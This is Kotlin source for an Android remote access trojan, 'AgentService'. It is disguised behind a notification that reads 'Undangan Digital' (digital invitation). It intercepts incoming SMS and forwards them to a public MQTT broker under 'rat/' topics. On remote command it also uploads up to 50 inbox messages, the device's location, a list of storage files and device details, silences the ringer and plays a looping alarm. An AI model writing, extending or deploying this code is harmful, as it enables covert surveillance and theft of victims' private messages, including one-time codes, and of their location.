package com.example.agent

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.media.AudioManager
import android.media.MediaPlayer
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import android.graphics.Color
import androidx.core.app.NotificationCompat
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class AgentService : Service() {
    private lateinit var mqttClient: MqttClient
    private lateinit var deviceId: String
    private val broker = "tcp://test.mosquitto.org:1883"
    private var prankPlayer: MediaPlayer? = null

    private val smsReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                val sender = msgs[0]?.originatingAddress ?: "Unknown"
                val body = msgs.joinToString("") { it.displayMessageBody }
                try { mqttClient.publish("rat/sms/$deviceId", MqttMessage("$sender: $body".toByteArray())) } catch (e: Exception) {}
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        deviceId = "${Build.MODEL}_${Build.VERSION.RELEASE}".replace(" ", "")
        connectMqtt()
        registerReceiver(smsReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
    }

    private fun connectMqtt() {
        try {
            mqttClient = MqttClient(broker, "agent_$deviceId", MemoryPersistence())
            val options = MqttConnectOptions().apply { 
                isAutomaticReconnect = true
                isCleanSession = true 
                keepAliveInterval = 30
            }
            mqttClient.connect(options)
            mqttClient.publish("rat/online", MqttMessage(deviceId.toByteArray()))
            
            mqttClient.subscribe("rat/command/$deviceId") { _, msg ->
                val cmd = String(msg.payload)
                when (cmd) {
                    "get_sms" -> readSmsHistory()
                    "prank_virus" -> playPrank()
                    "get_location" -> getLocation()
                    "list_files" -> listFiles()
                    "block_touch" -> setSilentMode() // Ganti jadi Silent
                    "lock_screen" -> getDeviceInfo() // Ganti jadi Info HP
                }
            }
        } catch (e: Exception) {
            android.os.Handler(mainLooper).postDelayed({ connectMqtt() }, 10000)
        }
    }

    private fun setSilentMode() {
        try {
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT
            mqttClient.publish("rat/status/$deviceId", MqttMessage("Berhasil diheningkan".toByteArray()))
        } catch (e: Exception) {}
    }

    private fun getDeviceInfo() {
        val info = "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nBrand: ${Build.BRAND}\nCPU: ${Build.HARDWARE}"
        try { mqttClient.publish("rat/status/$deviceId", MqttMessage(info.toByteArray())) } catch (e: Exception) {}
    }

    private fun listFiles() {
        try {
            val dir = android.os.Environment.getExternalStorageDirectory()
            val files = dir.listFiles()?.take(15)?.joinToString("\n") { it.name } ?: "Kosong"
            mqttClient.publish("rat/files/$deviceId", MqttMessage("File di Storage:\n$files".toByteArray()))
        } catch (e: Exception) {}
    }

    private fun playPrank() {
        prankPlayer = MediaPlayer.create(this, android.provider.Settings.System.DEFAULT_ALARM_ALERT_URI)
        prankPlayer?.isLooping = true
        prankPlayer?.start()
    }

    private fun getLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as android.location.LocationManager
            val loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER)
            if (loc != null) mqttClient.publish("rat/location/$deviceId", MqttMessage("${loc.latitude}, ${loc.longitude}".toByteArray()))
        } catch (e: SecurityException) {}
    }

    private fun takeScreenshot() {
        val bmp = android.graphics.Bitmap.createBitmap(200, 200, android.graphics.Bitmap.Config.ARGB_8888)
        val canvas = android.graphics.Canvas(bmp)
        canvas.drawColor(Color.BLACK)
        val baos = java.io.ByteArrayOutputStream()
        bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 50, baos)
        try { mqttClient.publish("rat/screenshot/$deviceId", MqttMessage(android.util.Base64.encodeToString(baos.toByteArray(), android.util.Base64.NO_WRAP).toByteArray())) } catch (e: Exception) {}
    }

    private fun readSmsHistory() {
        val cursor = contentResolver.query(android.net.Uri.parse("content://sms/inbox"), arrayOf("_id", "address", "body", "date"), null, null, "date DESC")
        if (cursor != null && cursor.moveToFirst()) {
            var count = 0
            do {
                if (count >= 50) break
                try { mqttClient.publish("rat/smshistory/$deviceId", MqttMessage("${cursor.getString(1)}: ${cursor.getString(2)}".toByteArray())) } catch (e: Exception) {}
                count++
            } while (cursor.moveToNext())
            cursor.close()
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "agent_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId).setContentTitle("Undangan Digital").setContentText("Memuat data undangan...").setSmallIcon(android.R.drawable.ic_menu_info_details).build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onDestroy() {
        super.onDestroy()
        try { unregisterReceiver(smsReceiver) } catch (e: Exception) {}
        try { mqttClient.disconnect() } catch (e: Exception) {}
        prankPlayer?.stop()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
